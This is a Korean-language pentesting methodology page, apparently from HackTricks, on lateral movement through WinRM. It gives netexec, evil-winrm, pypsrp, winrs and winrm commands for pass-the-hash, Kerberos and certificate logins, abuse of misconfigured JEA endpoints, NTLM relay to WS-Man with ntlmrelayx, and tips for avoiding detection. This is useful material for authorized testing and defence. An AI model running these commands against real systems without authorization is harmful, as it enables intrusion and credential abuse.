# WinRM

{{#include ../../banners/hacktricks-training.md}}

WinRM은 Windows 환경에서 가장 편리한 **측면 이동** 전송 방식 중 하나입니다. SMB 서비스를 만들기 위한 트릭 없이도 **WS-Man/HTTP(S)** 를 통해 원격 셸을 사용할 수 있기 때문입니다. 대상에서 **5985/5986** 포트를 열어 두었고 사용자 계정에 원격 접속 권한이 있다면, "유효한 자격 증명"에서 "대화형 셸"까지 빠르게 진행할 수 있는 경우가 많습니다.

**프로토콜/서비스 열거**, 리스너, WinRM 활성화, `Invoke-Command` 및 일반적인 클라이언트 사용법은 다음을 참조하세요.

{{#ref}}
../../network-services-pentesting/5985-5986-pentesting-winrm.md
{{#endref}}

## <span class="translation-source-anchor" id="why-operators-like-winrm"></span>운영자가 WinRM을 선호하는 이유

- SMB/RPC 대신 **HTTP/HTTPS**를 사용하므로 PsExec 방식의 실행이 차단된 환경에서도 작동하는 경우가 많습니다.
- **Kerberos**를 사용하면 재사용 가능한 자격 증명을 대상에 보내지 않아도 됩니다.
- **Windows**, **Linux**, **Python** 도구(`winrs`, `evil-winrm`, `pypsrp`, `netexec`)에서 원활하게 사용할 수 있습니다.
- 대화형 PowerShell 원격 접속 방식은 인증된 사용자 컨텍스트로 대상에서 **`wsmprovhost.exe`** 를 실행하며, 이는 서비스 기반 실행과 운영상 차이가 있습니다.

## <span class="translation-source-anchor" id="access-model-and-prerequisites"></span>접근 모델 및 사전 조건

실제로 WinRM을 통한 측면 이동이 성공하려면 다음 **세 가지**가 필요합니다.

1. 대상에 **WinRM 리스너** (`5985`/`5986`)가 실행 중이고 액세스를 허용하는 방화벽 규칙이 있어야 합니다.
2. 계정으로 엔드포인트에 **인증**할 수 있어야 합니다.
3. 계정에 **원격 세션을 열** 권한이 있어야 합니다.

해당 액세스 권한을 얻는 일반적인 방법:

- 대상에서 **로컬 관리자** 권한 보유.
- 최신 시스템에서는 **Remote Management Users** 그룹에, 해당 그룹을 계속 인정하는 시스템/구성 요소에서는 **WinRMRemoteWMIUsers__** 그룹에 속해 있는 경우.
- 로컬 보안 설명자 또는 PowerShell 원격 접속 ACL 변경을 통해 명시적으로 위임된 원격 접속 권한.

이미 관리자 권한으로 시스템을 제어하고 있다면, 여기에 설명된 기법을 사용해 **전체 관리자 그룹에 속하지 않아도 WinRM 액세스 권한을 위임**할 수 있다는 점도 기억하세요.

{{#ref}}
../active-directory-methodology/security-descriptors.md
{{#endref}}

### <span class="translation-source-anchor" id="authentication-gotchas-that-matter-during-lateral-movement"></span>측면 이동 시 중요한 인증 관련 주의 사항

- **Kerberos에는 호스트 이름/FQDN이 필요합니다**. IP 주소로 연결하면 클라이언트는 대개 **NTLM/Negotiate**로 대체합니다.
- **작업 그룹** 환경이나 교차 트러스트의 특수한 경우에는 NTLM을 사용하려면 대개 **HTTPS**를 사용하거나 클라이언트에서 대상을 **TrustedHosts**에 추가해야 합니다.
- 작업 그룹에서 Negotiate를 통해 **로컬 계정**을 사용하는 경우, 기본 제공 Administrator 계정을 사용하거나 `LocalAccountTokenFilterPolicy=1`로 설정하지 않으면 UAC 원격 제한으로 인해 액세스가 차단될 수 있습니다.
- PowerShell 원격 접속은 기본적으로 **`HTTP/<host>` SPN**을 사용합니다. `HTTP/<host>`이(가) 이미 다른 서비스 계정에 등록된 환경에서는 WinRM Kerberos가 `0x80090322` 오류와 함께 실패할 수 있습니다. 포트가 지정된 SPN을 사용하거나 해당 SPN이 존재하는 경우 **`WSMAN/<host>`** 으로 전환하세요.<sup>[[3]](#references)</sup>

암호 스프레이 공격으로 유효한 자격 증명을 확보했다면, WinRM을 통해 인증을 검증하는 것이 해당 자격 증명으로 셸에 접속할 수 있는지 확인하는 가장 빠른 방법인 경우가 많습니다:

{{#ref}}
../active-directory-methodology/password-spraying.md
{{#endref}}

## <span class="translation-source-anchor" id="linux-to-windows-lateral-movement"></span>Linux에서 Windows로의 측면 이동

### <span class="translation-source-anchor" id="netexec--crackmapexec-for-validation-and-one-shot-execution"></span>검증 및 일회성 실행을 위한 NetExec / CrackMapExec

```bash
# Validate creds and execute a simple command
netexec winrm <HOST_FQDN> -u <USER> -p '<PASSWORD>' -x "whoami /all"

# Pass-the-Hash
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -x "hostname"

# PowerShell command instead of cmd.exe
netexec winrm <HOST_FQDN> -u <USER> -H <NTHASH> -X '$PSVersionTable'
```

### <span class="translation-source-anchor" id="evil-winrm-for-interactive-shells"></span>대화형 셸을 위한 Evil-WinRM

`evil-winrm`은 **암호**, **NT 해시**, **Kerberos 티켓**, **클라이언트 인증서**, 파일 전송, 메모리 내 PowerShell/.NET 로딩을 지원하므로 Linux에서 사용하기 가장 편리한 대화형 옵션으로 남아 있습니다.

```bash
# Password
evil-winrm -i <HOST_FQDN> -u <USER> -p '<PASSWORD>'

# Pass-the-Hash
evil-winrm -i <HOST_FQDN> -u <USER> -H <NTHASH>

# Kerberos using an existing ccache/kirbi
export KRB5CCNAME=./user.ccache
evil-winrm -i <HOST_FQDN> -r <REALM.LOCAL>
```

### <span class="translation-source-anchor" id="kerberos-spn-edge-case-http-vs-wsman"></span>Kerberos SPN 예외 사례: `HTTP`와 `WSMAN`

기본 **`HTTP/<host>`** SPN으로 인해 Kerberos 인증이 실패하면, 대신 **`WSMAN/<host>`** 티켓을 요청하거나 사용해 보세요. 이는 `HTTP/<host>`이 이미 다른 서비스 계정에 연결된 강화된 환경이나 특이한 엔터프라이즈 환경에서 발생합니다.<sup>[[3]](#references)</sup>

```bash
# Example: use a WSMAN ticket instead of the default HTTP SPN
export KRB5CCNAME=administrator@WSMAN_srv01.domain.local@DOMAIN.LOCAL.ccache
evil-winrm -i srv01.domain.local -r DOMAIN.LOCAL --spn WSMAN
```

일반 `HTTP` 티켓이 아니라 **WSMAN** 서비스 티켓을 특별히 위조하거나 요청한 경우, **RBCD / S4U** 악용 이후에도 유용합니다.

### <span class="translation-source-anchor" id="certificate-based-authentication"></span>인증서 기반 인증

WinRM은 **클라이언트 인증서 인증**도 지원하지만, 대상에서 인증서를 **로컬 계정**에 매핑해야 합니다. 공격자 관점에서 이는 다음과 같은 경우에 중요합니다:

- WinRM용으로 이미 매핑된 유효한 클라이언트 인증서와 개인 키를 탈취하거나 내보낸 경우;
- **AD CS / 인증서 전달(Pass-the-Certificate)** 을 악용해 사용자 주체의 인증서를 얻은 다음 다른 인증 경로로 피벗한 경우;
- 암호 기반 원격 접속을 의도적으로 피하는 환경에서 작업하는 경우.

```bash
evil-winrm -i <HOST_FQDN> -S -c user.crt -k user.key
```

클라이언트 인증서 기반 WinRM은 암호/해시/Kerberos 인증보다 훨씬 드물지만, 사용 가능한 경우 암호를 변경한 뒤에도 유효한 **암호 없는 측면 이동** 경로가 될 수 있습니다.

### <span class="translation-source-anchor" id="python--automation-with-pypsrp"></span>Python / `pypsrp`를 사용한 자동화

운영자용 셸 대신 자동화가 필요하다면, `pypsrp`를 사용해 Python에서 WinRM/PSRP를 이용할 수 있으며 **NTLM**, **인증서 인증**, **Kerberos**, **CredSSP**를 지원합니다.<sup>[[2]](#references)</sup>

```python
from pypsrp.client import Client

client = Client(
    "srv01.domain.local",
    username="DOMAIN\\user",
    password="Password123!",
    ssl=False,
)
stdout, stderr, rc = client.execute_cmd("whoami /all")
print(stdout, stderr, rc)
```


상위 수준의 `Client` 래퍼보다 세밀한 제어가 필요하다면, 하위 수준의 `WSMan` + `RunspacePool` API가 운영자가 자주 마주치는 다음 두 가지 문제를 해결하는 데 유용합니다:

- 많은 PowerShell 클라이언트에서 기본으로 예상하는 `HTTP` 대신 Kerberos 서비스/SPN으로 **`WSMAN`** 을 강제 지정하는 경우;
- `Microsoft.PowerShell` 대신 **JEA** / 사용자 지정 세션 구성과 같은 **기본값이 아닌 PSRP 엔드포인트**에 연결하는 경우.

```python
from pypsrp.wsman import WSMan
from pypsrp.powershell import PowerShell, RunspacePool

wsman = WSMan(
    "srv01.domain.local",
    auth="kerberos",
    ssl=False,
    negotiate_service="WSMAN",
)

with wsman, RunspacePool(wsman, configuration_name="MyJEAEndpoint") as pool, PowerShell(pool) as ps:
    ps.add_script("whoami; Get-Command")
    output = ps.invoke()
    print(output)
```

### <span class="translation-source-anchor" id="custom-psrp-endpoints-and-jea-matter-during-lateral-movement"></span>측면 이동 중 사용자 지정 PSRP 엔드포인트와 JEA가 중요한 이유

WinRM 인증에 성공했다고 해서 항상 제한 없는 기본 `Microsoft.PowerShell` 엔드포인트에 접속할 수 있는 것은 **아닙니다** . 성숙한 환경에서는 자체 ACL과 실행 계정 동작을 갖춘 **사용자 지정 세션 구성**이나 **JEA** 엔드포인트를 공개할 수 있습니다.<sup>[[1]](#references)</sup>

이미 Windows 호스트에서 코드 실행 권한을 확보했고 사용 가능한 원격 관리 인터페이스를 파악하려면, 등록된 엔드포인트를 열거하세요:

```powershell
Get-PSSessionConfiguration | Select-Object Name, Permission
```

유용한 엔드포인트가 있으면 기본 셸 대신 해당 엔드포인트를 명시적으로 지정하세요:

```powershell
Enter-PSSession -ComputerName srv01.domain.local -ConfigurationName MyJEAEndpoint
```

실질적인 공격 관점의 시사점:

- **제한된** 엔드포인트도 서비스 제어, 파일 액세스, 프로세스 생성 또는 임의의 .NET/외부 명령 실행에 필요한 cmdlet/함수만 노출한다면 측면 이동에 충분할 수 있습니다.
- **잘못 구성된 JEA** 역할은 `Start-Process`, 광범위한 와일드카드, 쓰기 가능한 공급자 또는 의도된 제한을 우회할 수 있게 해 주는 사용자 지정 프록시 함수와 같은 위험한 명령을 노출할 때 특히 유용합니다.
- **RunAs 가상 계정** 또는 **gMSA**를 사용하는 엔드포인트는 실행하는 명령의 유효 보안 컨텍스트를 바꿉니다. 특히 gMSA 기반 엔드포인트는 일반 WinRM 세션에서 흔히 발생하는 위임 문제에 부딪히지 않더라도 **두 번째 홉에서 네트워크 ID**를 제공할 수 있습니다.

사용자 지정 제한 엔드포인트에서는 유효한 명령 권한과 스크립트 권한을 별도로 확인하세요. `Get-Command` 목록이 짧다는 사실만으로 기존 `.ps1` 파일을 실행할 수 없다고 단정할 수는 없습니다. [JEA 역할 기능](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities)은 호출할 수 있는 스크립트 경로를 명시적으로 제어합니다. 다른 사용자 지정 엔드포인트에는 다른 세션 규칙이 적용될 수 있습니다. 허용된 스크립트가 저장된 `SecureString`을 사용해 다른 호스트에 대한 자격 증명을 만드는 경우, 명시적 키 없이 만든 블롭에는 [Windows DPAPI](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertfrom-securestring)가 사용되며, 일반적으로 이를 복호화하려면 보호에 사용된 사용자 및 컴퓨터 컨텍스트가 필요합니다. 쓰기 가능한 소스나 복사한 블롭을 호스트 간 권한 상승 경로로 간주하기 전에 스크립트의 ACL, 허용된 호출 방식, 실행 계정의 ID, 후속 자격 증명의 권한을 검토하세요. 수동 열거 중에는 보호된 값을 출력하지 마세요.

파일 경로를 받는 JEA 사용자 지정 함수라면 등록된 엔드포인트 ACL, 매핑된 역할 기능, 유효 실행 계정을 함께 검토하세요. 호출자는 `NoLanguage` 모드일 수 있지만 함수 본문은 시스템의 기본 언어 모드에서 실행될 수 있습니다. 가상 계정에 로컬 관리자 권한이 있을 수도 있습니다. 함수가 허용된 디렉터리를 원시 문자열 접두사로 검사한 뒤 전달된 경로를 읽는다면, `..` 구성 요소를 통해 해당 디렉터리 바깥의 경로로 이동할 수 있습니다. 경계는 함수의 ID로 확인한 실제 경로이지, 호출자의 언어 모드나 겉으로 보이는 접두사가 아닙니다. 읽을 수 있는 `.psrc` 또는 `.pssc` 파일을 권한 있는 파일 읽기 취약점으로 간주하기 전에 호출 가능한 함수와 최종 경로 검증을 확인하세요. Microsoft의 [JEA 역할 기능](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/role-capabilities) 및 [보안 고려 사항](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations) 지침을 참조하세요.

## <span class="translation-source-anchor" id="windows-native-winrm-lateral-movement"></span>Windows 기본 제공 기능을 활용한 WinRM 측면 이동

### `winrs.exe`

`winrs.exe`는 기본 제공 도구이며, 대화형 PowerShell 원격 세션을 열지 않고도 **기본 WinRM 명령 실행**을 할 때 유용합니다:

```cmd
winrs -r:srv01.domain.local cmd /c whoami
winrs -r:https://srv01.domain.local:5986 -u:DOMAIN\\user -p:Password123! hostname
```

실무에서 쉽게 잊지만 중요한 플래그 두 가지:

- 원격 주체가 로컬 관리자가 **아닌** 경우 `/noprofile`이 필요한 경우가 많습니다.
- `/allowdelegate`를 사용하면 원격 셸에서 자격 증명을 **세 번째 호스트**에 사용할 수 있습니다(예: 명령에 `\\fileserver\share`가 필요한 경우).

```cmd
winrs -r:srv01.domain.local /noprofile cmd /c set
winrs -r:srv01.domain.local /allowdelegate cmd /c dir \\fileserver.domain.local\share
```

실무에서 `winrs.exe`는 흔히 다음과 비슷한 원격 프로세스 체인을 생성합니다:

```text
svchost.exe (DcomLaunch) -> winrshost.exe -> cmd.exe /c <command>
```

서비스 기반 실행이나 대화형 PSRP 세션과는 다르므로 이 점을 기억해 두는 것이 좋습니다.

### <span class="translation-source-anchor" id="winrmcmd--ws-man-com-instead-of-powershell-remoting"></span>PowerShell 원격 대신 `winrm.cmd` / WS-Man COM 사용

`Enter-PSSession` 없이 WS-Man을 통해 WMI 클래스를 호출하여 **WinRM 전송 방식**으로도 명령을 실행할 수 있습니다. 이 경우 전송은 계속 WinRM을 사용하지만 원격 실행 수단은 **WMI `Win32_Process.Create`** 가 됩니다:

```cmd
winrm invoke Create wmicimv2/Win32_Process @{CommandLine="cmd.exe /c whoami > C:\\Windows\\Temp\\who.txt"} -r:srv01.domain.local
```

이 접근 방식은 다음과 같은 경우에 유용합니다:

- PowerShell 로깅을 엄격하게 모니터링하는 경우.
- 일반적인 PS 원격 관리 워크플로는 사용하지 않으면서 **WinRM 전송**을 원하는 경우.
- **`WSMan.Automation`** COM 개체를 이용한 사용자 지정 도구를 만들거나 사용하는 경우.

## <span class="translation-source-anchor" id="ntlm-relay-to-winrm-ws-man"></span>WinRM(WS-Man)으로 NTLM 릴레이

서명으로 SMB 릴레이가 차단되고 LDAP 릴레이에도 제약이 있는 경우, **WS-Man/WinRM**은 여전히 매력적인 릴레이 대상일 수 있습니다. 최신 `ntlmrelayx.py`에는 **WinRM 릴레이 서버**가 포함되어 있으며, **`wsman://`** 또는 **`winrms://`** 대상으로 릴레이할 수 있습니다.

```bash
# Relay to HTTP WinRM
ntlmrelayx.py -t wsman://srv01.domain.local --no-smb-server -smb2support

# Relay to HTTPS WinRM
ntlmrelayx.py -t winrms://srv01.domain.local --no-smb-server -smb2support
```

실무상 유의할 점 두 가지:

- 대상이 **NTLM**을 허용하고 릴레이된 보안 주체에 WinRM 사용 권한이 있을 때 릴레이가 가장 유용합니다.
- 최근 Impacket 코드는 **`WSMANIDENTIFY: unauthenticated`** 요청을 별도로 처리하므로, `Test-WSMan` 방식의 탐색 요청이 릴레이 흐름을 중단시키지 않습니다.

첫 번째 WinRM 세션을 확보한 뒤 다중 홉 제약을 확인하려면 다음을 살펴보세요:

{{#ref}}
../active-directory-methodology/kerberos-double-hop-problem.md
{{#endref}}

## <span class="translation-source-anchor" id="opsec-and-detection-notes"></span>OPSEC 및 탐지 관련 참고 사항

- **대화형 PowerShell 원격 관리**를 사용하면 일반적으로 대상에 **`wsmprovhost.exe`** 가 생성됩니다.
- **`winrs.exe`** 는 일반적으로 **`winrshost.exe`** 를 생성한 다음 요청된 자식 프로세스를 생성합니다.
- 사용자 지정 **JEA** 엔드포인트는 **`WinRM_VA_*`** 가상 계정 또는 구성된 **gMSA** 권한으로 작업을 실행할 수 있습니다. 따라서 일반 사용자 컨텍스트 셸과 비교해 원격 측정 데이터와 두 번째 홉 동작이 모두 달라집니다.<sup>[[1]](#references)</sup>
- 원시 `cmd.exe` 대신 PSRP를 사용하는 경우 **네트워크 로그온** 원격 측정 데이터, WinRM 서비스 이벤트, PowerShell 운영 및 스크립트 블록 로깅이 기록될 수 있습니다.
- 단일 명령만 필요한 경우, `winrs.exe` 또는 일회성 WinRM 실행이 장시간 유지되는 대화형 원격 관리 세션보다 덜 눈에 띌 수 있습니다.
- Kerberos를 사용할 수 있다면, 신뢰 관련 문제와 클라이언트 측 `TrustedHosts` 설정 변경의 번거로움을 줄이기 위해 IP + NTLM보다 **FQDN + Kerberos**를 우선 사용하세요.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Microsoft: JEA 보안 고려 사항](https://learn.microsoft.com/en-us/powershell/scripting/security/remoting/jea/security-considerations?view=powershell-7.6)
- [2] [pypsrp README](https://github.com/jborean93/pypsrp)
- [3] [Microsoft: WinRM을 통해 PowerShell을 원격 서버에 연결할 때 발생하는 오류 `0x80090322`](https://learn.microsoft.com/en-us/troubleshoot/windows-server/system-management-components/error-0x80090322-when-connecting-powershell-to-remote-server-via-winrm)


{{#include ../../banners/hacktricks-training.md}}
